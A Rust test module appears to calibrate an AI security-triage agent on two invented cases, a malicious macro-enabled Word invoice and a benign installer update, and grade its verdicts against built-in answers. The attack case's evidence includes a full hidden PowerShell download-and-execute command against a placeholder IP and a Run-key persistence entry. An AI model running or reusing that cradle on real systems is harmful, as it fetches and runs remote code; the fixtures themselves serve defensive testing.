//! Two made-up cases that a model has to get right before 403 relies on it.
//!
//! They use the same prompts, tools and checks as a real case, so they also
//! show that the key, the model and the connection work.

use crate::agent::{investigate, CaseFile, Model, Rejected, Stopped};
use crate::redact::Redactor;
use common::guard::{CaseVerdict, EvidenceFact, EvidenceKind};
use common::VerdictLevel;
use std::time::Duration;

type Facts = &'static [(EvidenceKind, &'static str, &'static str)];

pub struct Question {
    pub title: &'static str,
    pub is_attack: bool,
    facts: Facts,
}

use EvidenceKind::{Activity, Alert, FileText, History, ProcessTree, ProgramFile};

pub const QUESTIONS: [Question; 2] = [
    Question {
        title: "A Word file that starts a hidden download",
        is_attack: true,
        facts: &[
            (Alert, "Rule", "office_spawns_script_host"),
            (Alert, "What it found", "An Office program started a script program"),
            (Alert, "Program", "powershell.exe"),
            (Alert, "Command", "powershell.exe -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -Command IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.44/u.ps1')"),
            (Alert, "State", "frozen by 403 until the case is decided"),
            (ProcessTree, "Started by", r#"WINWORD.EXE "C:\Users\sam\Downloads\Invoice_8841.docm""#),
            (ProcessTree, "Which was started by", "explorer.exe"),
            (ProgramFile, "Path", r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"),
            (ProgramFile, "Signature", "signed by Microsoft Windows"),
            (Activity, "Connection", "203.0.113.44 port 80, first time on this PC"),
            (Activity, "File written", r"C:\Users\sam\AppData\Roaming\svchost.exe, a program that is not signed"),
            (Activity, "Registry", r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run, value Updater, starts C:\Users\sam\AppData\Roaming\svchost.exe"),
            (History, "Earlier starts of this program by Word", "none"),
        ],
    },
    Question {
        title: "A normal update of a program",
        is_attack: false,
        facts: &[
            (Alert, "Rule", "unsigned_user_writable_path"),
            (Alert, "What it found", "A program that is not signed ran from a folder that any program can write to"),
            (Alert, "Program", "photo-sorter-setup-2.4.1.exe"),
            (Alert, "Command", r#""C:\Users\sam\Downloads\photo-sorter-setup-2.4.1.exe""#),
            (Alert, "State", "still running"),
            (ProcessTree, "Started by", "explorer.exe"),
            (ProcessTree, "Started", r#""C:\Users\sam\AppData\Local\Programs\Photo Sorter\photo-sorter.exe""#),
            (ProgramFile, "Path", r"C:\Users\sam\Downloads\photo-sorter-setup-2.4.1.exe"),
            (ProgramFile, "Signature", "no valid signature found"),
            (ProgramFile, "Downloaded", "from https://github.com/photo-sorter/photo-sorter/releases/download/v2.4.1/photo-sorter-setup-2.4.1.exe"),
            (ProgramFile, "403's file model", "risk 0.021 of 1, below the level that raises an alert"),
            (Activity, "Files written", r"41 files, all in C:\Users\sam\AppData\Local\Programs\Photo Sorter"),
            (Activity, "Connections", "none"),
            (History, "Earlier versions", r"photo-sorter-setup-2.3.0.exe ran on this PC four months ago, without an alert after it"),
            (History, "Times photo-sorter.exe ran", "212 in the last 7 days"),
            (FileText, "Text in the file", "Inno Setup Setup Data (6.4.3)"),
        ],
    },
];

/// A made-up case with fixed evidence.
#[derive(Default)]
pub struct Paper {
    facts: Vec<EvidenceFact>,
}

impl Paper {
    pub fn add(&mut self, kind: EvidenceKind, label: &str, value: &str) {
        let number = self.facts.iter().filter(|fact| fact.kind == kind).count() + 1;
        self.facts.push(EvidenceFact {
            id: format!("{}.{number}", kind.as_str()),
            kind,
            label: label.to_string(),
            value: value.to_string(),
        });
    }
}

impl CaseFile for Paper {
    fn evidence(&mut self, kind: EvidenceKind) -> Result<Vec<EvidenceFact>, Rejected> {
        let wanted = self.facts.iter().filter(|fact| fact.kind == kind);
        Ok(wanted.cloned().collect())
    }

    fn submit(&mut self, verdict: CaseVerdict) -> Result<(), Rejected> {
        let known = |id: &String| self.facts.iter().any(|fact| fact.id == *id);
        match verdict.cited.iter().find(|id| !known(id)) {
            Some(id) => Err(Rejected::Fix(format!("there is no fact {id}"))),
            None if verdict.cited.is_empty() => Err(Rejected::Fix(
                "cite the facts that decide the verdict".into(),
            )),
            None => Ok(()),
        }
    }
}

pub fn answer(
    model: &Model<'_>,
    question: &Question,
    time: Duration,
) -> Result<CaseVerdict, Stopped> {
    let mut paper = Paper::default();
    for (kind, label, value) in question.facts {
        paper.add(*kind, label, value);
    }
    investigate(model, &mut paper, Redactor::off(), time)
}

/// An attack has to be called one. A normal program must not be.
pub fn is_right(question: &Question, verdict: VerdictLevel) -> bool {
    question.is_attack == (verdict == VerdictLevel::Malicious)
}
